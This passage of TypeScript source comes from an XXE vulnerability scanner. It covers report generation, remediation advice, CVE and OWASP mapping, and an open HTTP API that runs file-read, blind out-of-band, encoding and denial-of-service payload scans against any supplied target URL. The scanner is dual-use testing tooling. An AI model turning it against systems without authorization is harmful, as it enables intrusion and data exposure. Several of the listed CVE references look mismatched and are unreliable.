      byPayloadType: byPayloadType as unknown as Record<XXEPayloadType, { tested: number; found: number }>,
      bySeverity: bySeverity as unknown as Record<Severity, number>,
      topVulnerabilities,
      scanDuration: duration,
      dosVulnerabilities,
    };
  }

  /**
   * Get available payload types
   */
  static getPayloadTypes(): XXEPayloadType[] {
    return Object.values(XXEPayloadType);
  }

  /**
   * Get payload counts per type
   */
  static getPayloadCounts(): Record<XXEPayloadType, number> {
    const db = new XXEPayloadDatabase();
    const counts = {} as Record<XXEPayloadType, number>;

    for (const [type, payloads] of db.getAll()) {
      counts[type] = payloads.length;
    }

    return counts;
  }

  /**
   * Generate vulnerability report from scan results
   */
  generateReport(scanResult: XXEScanResult): XXEVulnerability[] {
    const vulnerabilities: XXEVulnerability[] = [];

    for (const result of scanResult.results.filter(r => r.vulnerable)) {
      const vuln: XXEVulnerability = {
        id: `XXE-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
        type: this.getVulnType(result.payloadType),
        severity: this.getSeverityFromConfidence(result.confidence),
        title: this.generateTitle(result),
        description: this.generateDescription(result),
        payload: result.payload,
        contentType: result.contentType,
        evidence: result.evidence || 'No evidence captured',
        confidence: result.confidence,
        remediation: this.getRemediation(result.payloadType),
        cveReferences: this.getCVEs(result.payloadType),
        owaspCategory: this.getOWASPCategory(result.payloadType),
        impact: this.getImpact(result.payloadType),
      };

      vulnerabilities.push(vuln);
    }

    return vulnerabilities;
  }

  private getVulnType(type: XXEPayloadType): string {
    switch (type) {
      case XXEPayloadType.BLIND_OOB_HTTP:
      case XXEPayloadType.BLIND_OOB_DNS:
      case XXEPayloadType.BLIND_OOB_FTP:
        return 'Blind XXE (Out-of-Band)';
      case XXEPayloadType.DOS_BILLION_LAUGHS:
      case XXEPayloadType.DOS_YAML_BOMB:
      case XXEPayloadType.DOS_ENTITY_EXPANSION:
        return 'XML Entity Expansion Denial of Service';
      case XXEPayloadType.FILE_UPLOAD_SVG:
      case XXEPayloadType.FILE_UPLOAD_DOCX:
      case XXEPayloadType.FILE_UPLOAD_XLSX:
        return 'XXE via File Upload';
      case XXEPayloadType.SOAP_ENVELOPE:
        return 'XXE via SOAP Envelope';
      case XXEPayloadType.ATOM_FEED:
      case XXEPayloadType.RSS_FEED:
        return 'XXE via Feed Parser';
      default:
        return 'XML External Entity Injection';
    }
  }

  private getSeverityFromConfidence(confidence: number): Severity {
    if (confidence >= 0.85) return Severity.CRITICAL;
    if (confidence >= 0.7) return Severity.HIGH;
    if (confidence >= 0.5) return Severity.MEDIUM;
    if (confidence >= 0.3) return Severity.LOW;
    return Severity.INFO;
  }

  private generateTitle(result: XXEPayloadResult): string {
    const typeNames: Record<XXEPayloadType, string> = {
      [XXEPayloadType.BASIC_FILE_READ]: 'Basic XXE File Read',
      [XXEPayloadType.PARAMETER_ENTITY]: 'Parameter Entity XXE',
      [XXEPayloadType.BLIND_OOB_HTTP]: 'Blind XXE (HTTP OOB)',
      [XXEPayloadType.BLIND_OOB_DNS]: 'Blind XXE (DNS OOB)',
      [XXEPayloadType.BLIND_OOB_FTP]: 'Blind XXE (FTP OOB)',
      [XXEPayloadType.UTF7_ENCODED]: 'UTF-7 Encoded XXE',
      [XXEPayloadType.UTF16_ENCODED]: 'UTF-16 Encoded XXE',
      [XXEPayloadType.ISO2022JP_ENCODED]: 'ISO-2022-JP Encoded XXE',
      [XXEPayloadType.EBCDIC_ENCODED]: 'EBCDIC Encoded XXE',
      [XXEPayloadType.CONTENT_TYPE_XML]: 'XXE via application/xml',
      [XXEPayloadType.CONTENT_TYPE_TEXT_XML]: 'XXE via text/xml',
      [XXEPayloadType.CONTENT_TYPE_MODIFIED]: 'XXE via Modified Content-Type',
      [XXEPayloadType.FILE_UPLOAD_SVG]: 'XXE via SVG Upload',
      [XXEPayloadType.FILE_UPLOAD_DOCX]: 'XXE via DOCX Upload',
      [XXEPayloadType.FILE_UPLOAD_XLSX]: 'XXE via XLSX Upload',
      [XXEPayloadType.SOAP_ENVELOPE]: 'XXE via SOAP Envelope',
      [XXEPayloadType.ATOM_FEED]: 'XXE via Atom Feed',
      [XXEPayloadType.RSS_FEED]: 'XXE via RSS Feed',
      [XXEPayloadType.PDF_UPLOAD]: 'XXE via PDF Upload',
      [XXEPayloadType.DOS_BILLION_LAUGHS]: 'Billion Laughs Attack',
      [XXEPayloadType.DOS_YAML_BOMB]: 'YAML Bomb Variant',
      [XXEPayloadType.DOS_ENTITY_EXPANSION]: 'Entity Expansion DoS',
      [XXEPayloadType.ERROR_BASED]: 'Error-Based XXE Detection',
      [XXEPayloadType.EXTERNAL_DTD]: 'External DTD Inclusion',
      [XXEPayloadType.CDATA_INJECTION]: 'CDATA Injection XXE',
      [XXEPayloadType.COMMENT_BASED]: 'Comment-Based XXE',
      [XXEPayloadType.PROCESSING_INSTRUCTION]: 'Processing Instruction XXE',
    };

    return `${typeNames[result.payloadType]} Detected`;
  }

  private generateDescription(result: XXEPayloadResult): string {
    return `An ${this.getVulnType(result.payloadType)} vulnerability was detected using ${result.contentType} content type. Confidence score: ${(result.confidence * 100).toFixed(1)}%. Evidence: ${result.evidence || 'None captured'}`;
  }

  private getRemediation(type: XXEPayloadType): string {
    const remediations: Partial<Record<XXEPayloadType, string>> = {
      [XXEPayloadType.BASIC_FILE_READ]: 'Disable external entity processing in your XML parser. Use parser configurations that disable DTDs entirely.',
      [XXEPayloadType.PARAMETER_ENTITY]: 'Disable parameter entity processing. Configure XML parser to not process external DTDs.',
      [XXEPayloadType.BLIND_OOB_HTTP]: 'Disable all external entity loading. Block outbound HTTP requests from XML parser context.',
      [XXEPayloadType.BLIND_OOB_DNS]: 'Configure DNS resolution restrictions for XML parsers. Disable external entity resolution.',
      [XXEPayloadType.DOS_BILLION_LAUGHS]: 'Implement entity expansion limits in XML parser. Set maximum entity expansion depth and size limits.',
      [XXEPayloadType.DOS_ENTITY_EXPANSION]: 'Configure entity expansion limits. Use streaming XML parsers that limit memory usage.',
      [XXEPayloadType.FILE_UPLOAD_SVG]: 'Validate uploaded SVG files. Sanitize XML content before processing. Disable entity resolution in image processors.',
      [XXEPayloadType.SOAP_ENVELOPE]: 'Configure SOAP framework to disable DTD processing. Validate and sanitize all incoming XML.',
    };

    return remediations[type] || 'Disable DTD processing and external entity resolution in your XML parser. Use a secure configuration that disables external entity loading completely.';
  }

  private getCVEs(type: XXEPayloadType): string[] {
    const cveMap: Partial<Record<XXEPayloadType, string[]>> = {
      [XXEPayloadType.BASIC_FILE_READ]: ['CVE-2019-12384', 'CVE-2018-8088', 'CVE-2020-10675'],
      [XXEPayloadType.PARAMETER_ENTITY]: ['CVE-2019-12384', 'CVE-2020-10675'],
      [XXEPayloadType.BLIND_OOB_HTTP]: ['CVE-2019-12384'],
      [XXEPayloadType.DOS_BILLION_LAUGHS]: ['CVE-2018-8088', 'CVE-2019-12384'],
      [XXEPayloadType.DOS_ENTITY_EXPANSION]: ['CVE-2018-8088', 'CVE-2020-10675'],
      [XXEPayloadType.FILE_UPLOAD_SVG]: ['CVE-2020-10675', 'CVE-2019-12384'],
      [XXEPayloadType.SOAP_ENVELOPE]: ['CVE-2013-4547', 'CVE-2017-9791'],
    };

    return cveMap[type] || ['CVE-2019-12384'];
  }

  private getOWASPCategory(type: XXEPayloadType): string {
    switch (type) {
      case XXEPayloadType.DOS_BILLION_LAUGHS:
      case XXEPayloadType.DOS_YAML_BOMB:
      case XXEPayloadType.DOS_ENTITY_EXPANSION:
        return 'A05:2021-Security Misconfiguration';
      default:
        return 'A03:2021-Injection';
    }
  }

  private getImpact(type: XXEPayloadType): XXEVulnerability['impact'] {
    const isDoSType = this.isDoSPayloadType(type);
    const isBlindType = [
      XXEPayloadType.BLIND_OOB_HTTP,
      XXEPayloadType.BLIND_OOB_DNS,
      XXEPayloadType.BLIND_OOB_FTP,
    ].includes(type);

    return {
      dataExposure: !isDoSType,
      dosPossible: isDoSType,
      sstiPossible: false,
      ssrfPossible: isBlindType,
    };
  }
}

// ============================================================================
// HTTP API Server
// ============================================================================

/**
 * Start the HTTP API server
 */
function startServer(port: number = 3044): void {
  const server = serve({
    port,
    async fetch(req: Request): Promise<Response> {
      const url = new URL(req.url);

      // CORS headers
      const corsHeaders = {
        'Access-Control-Allow-Origin': '*',
        'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
        'Access-Control-Allow-Headers': 'Content-Type, Authorization',
        'Content-Type': 'application/json',
      };

      // Handle preflight
      if (req.method === 'OPTIONS') {
        return new Response(null, { status: 204, headers: corsHeaders });
      }

      try {
        // Health check endpoint
        if (url.pathname === '/health' || url.pathname === '/') {
          return Response.json({
            success: true,
            data: {
              service: 'XML External Entity (XXE) Vulnerability Scanner',
              version: '1.0.0',
              status: 'healthy',
              uptime: process.uptime(),
              port,
              endpoints: [
                'GET /health - Service health check',
                'GET /api/payload-types - List XXE payload types',
                'GET /api/payload-counts - Payload counts per type',
                'POST /api/scan - Run full XXE scan',
                'POST /api/quick-scan - Quick scan (essential payloads)',
                'POST /api/comprehensive - Comprehensive scan (all payloads)',
                'POST /api/blind-scan - Blind/OOB XXE focused scan',
                'POST /api/encoding-scan - Encoded XXE focused scan',
              ],
              totalPayloads: new XXEPayloadDatabase().getTotalCount(),
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // List payload types
        if (url.pathname === '/api/payload-types') {
          return Response.json({
            success: true,
            data: {
              types: Object.values(XXEPayloadType),
              descriptions: {
                [XXEPayloadType.BASIC_FILE_READ]: 'Standard XXE file read attacks using general entities',
                [XXEPayloadType.PARAMETER_ENTITY]: 'Parameter entity attacks for advanced exploitation',
                [XXEPayloadType.BLIND_OOB_HTTP]: 'Blind XXE via HTTP out-of-band data exfiltration',
                [XXEPayloadType.BLIND_OOB_DNS]: 'Blind XXE via DNS out-of-band detection',
                [XXEPayloadType.BLIND_OOB_FTP]: 'Blind XXE via FTP out-of-band detection',
                [XXEPayloadType.UTF7_ENCODED]: 'UTF-7 encoded XXE bypass techniques',
                [XXEPayloadType.UTF16_ENCODED]: 'UTF-16 (BE/LE) encoded XXE payloads',
                [XXEPayloadType.ISO2022JP_ENCODED]: 'ISO-2022-JP/JIS encoded XXE payloads',
                [XXEPayloadType.EBCDIC_ENCODED]: 'EBCDIC (CP037) encoded XXE payloads',
                [XXEPayloadType.CONTENT_TYPE_XML]: 'XXE via application/xml Content-Type',
                [XXEPayloadType.CONTENT_TYPE_TEXT_XML]: 'XXE via text/xml Content-Type',
                [XXEPayloadType.CONTENT_TYPE_MODIFIED]: 'XXE via modified/mismatched Content-Type',
                [XXEPayloadType.FILE_UPLOAD_SVG]: 'XXE via malicious SVG file upload',
                [XXEPayloadType.FILE_UPLOAD_DOCX]: 'XXE via malicious DOCX file upload',
                [XXEPayloadType.FILE_UPLOAD_XLSX]: 'XXE via malicious XLSX file upload',
                [XXEPayloadType.SOAP_ENVELOPE]: 'XXE via SOAP envelope injection',
                [XXEPayloadType.ATOM_FEED]: 'XXE via Atom/RSS feed parsing',
                [XXEPayloadType.RSS_FEED]: 'XXE via RSS feed parsing',
                [XXEPayloadType.PDF_UPLOAD]: 'XXE via PDF file upload',
                [XXEPayloadType.DOS_BILLION_LAUGHS]: 'Billion laughs DoS attack detection',
                [XXEPayloadType.DOS_YAML_BOMB]: 'YAML bomb variant DoS detection',
                [XXEPayloadType.DOS_ENTITY_EXPANSION]: 'General entity expansion DoS detection',
                [XXEPayloadType.ERROR_BASED]: 'Error-based XXE detection (file contents in errors)',
                [XXEPayloadType.EXTERNAL_DTD]: 'External DTD inclusion attacks',
                [XXEPayloadType.CDATA_INJECTION]: 'XXE via CDATA section injection',
                [XXEPayloadType.COMMENT_BASED]: 'XXE via XML comment extraction',
                [XXEPayloadType.PROCESSING_INSTRUCTION]: 'XXE via processing instruction abuse',
              },
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Get payload counts
        if (url.pathname === '/api/payload-counts') {
          return Response.json({
            success: true,
            data: XXEScanner.getPayloadCounts(),
            total: new XXEPayloadDatabase().getTotalCount(),
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Run full scan
        if (url.pathname === '/api/scan' && req.method === 'POST') {
          const body = await req.json() as XXEScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new XXEScanner(body);
          const result = await scanner.scan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Quick scan
        if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
          const body = await req.json() as XXEScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new XXEScanner(body);
          const result = await scanner.quickScan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Comprehensive scan
        if (url.pathname === '/api/comprehensive' && req.method === 'POST') {
          const body = await req.json() as XXEScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new XXEScanner(body);
          const result = await scanner.comprehensiveScan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Blind XXE scan
        if (url.pathname === '/api/blind-scan' && req.method === 'POST') {
          const body = await req.json() as XXEScannerConfig & { oobCallbackUrl?: string };

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new XXEScanner(body);
          const result = await scanner.blindXXEScan(body.oobCallbackUrl);
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
              note: 'Blind XXE requires monitoring OOB callback server for confirmation',
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // Encoding scan
        if (url.pathname === '/api/encoding-scan' && req.method === 'POST') {
          const body = await req.json() as XXEScannerConfig;

          if (!body.targetUrl) {
            return Response.json({
              success: false,
              error: 'targetUrl is required',
              timestamp: new Date().toISOString(),
            }, { status: 400, headers: corsHeaders });
          }

          const scanner = new XXEScanner(body);
          const result = await scanner.encodingScan();
          const report = scanner.generateReport(result);

          return Response.json({
            success: true,
            data: {
              scan: result,
              vulnerabilities: report,
              totalVulnerabilities: report.length,
            },
            timestamp: new Date().toISOString(),
          }, { headers: corsHeaders });
        }

        // 404 for unknown routes
        return Response.json({
          success: false,
          error: 'Endpoint not found',
          availableEndpoints: [
            'GET /health',
            'GET /api/payload-types',
            'GET /api/payload-counts',
            'POST /api/scan',
            'POST /api/quick-scan',
            'POST /api/comprehensive',
            'POST /api/blind-scan',
            'POST /api/encoding-scan',
          ],
          timestamp: new Date().toISOString(),
        }, { status: 404, headers: corsHeaders });

      } catch (error) {
        console.error('Server error:', error);
        return Response.json({
          success: false,
          error: error instanceof Error ? error.message : 'Internal server error',
          timestamp: new Date().toISOString(),
        }, { status: 500, headers: corsHeaders });
      }
    },
  });

  console.log(`
╔═══════════════════════════════════════════════════════════════╗
║     XML External Entity (XXE) Vulnerability Scanner           ║
║                                                               ║
║     Version: 1.0.0                                            ║
║     Port: ${port}                                                ║
║     Total Payloads: ${new XXEPayloadDatabase().getTotalCount()}+                              ║
║                                                               ║
║     Endpoints:                                                ║
║     GET  /health           - Service health                   ║
║     GET  /api/payload-types - List payload types              ║
║     GET  /api/payload-counts - Payload statistics             ║
║     POST /api/scan          - Full XXE vulnerability scan     ║
║     POST /api/quick-scan    - Quick scan                      ║
║     POST /api/comprehensive - Comprehensive scan              ║
║     POST /api/blind-scan    - Blind/OOB XXE scan              ║
║     POST /api/encoding-scan - Encoded XXE scan               ║
╚═══════════════════════════════════════════════════════════════╝
  `);
}

// Start server when run directly
const PORT = parseInt(process.env.PORT || '3044', 10);
startServer(PORT);

// Keep the process alive
setInterval(() => {}, 1000);

export default startServer;
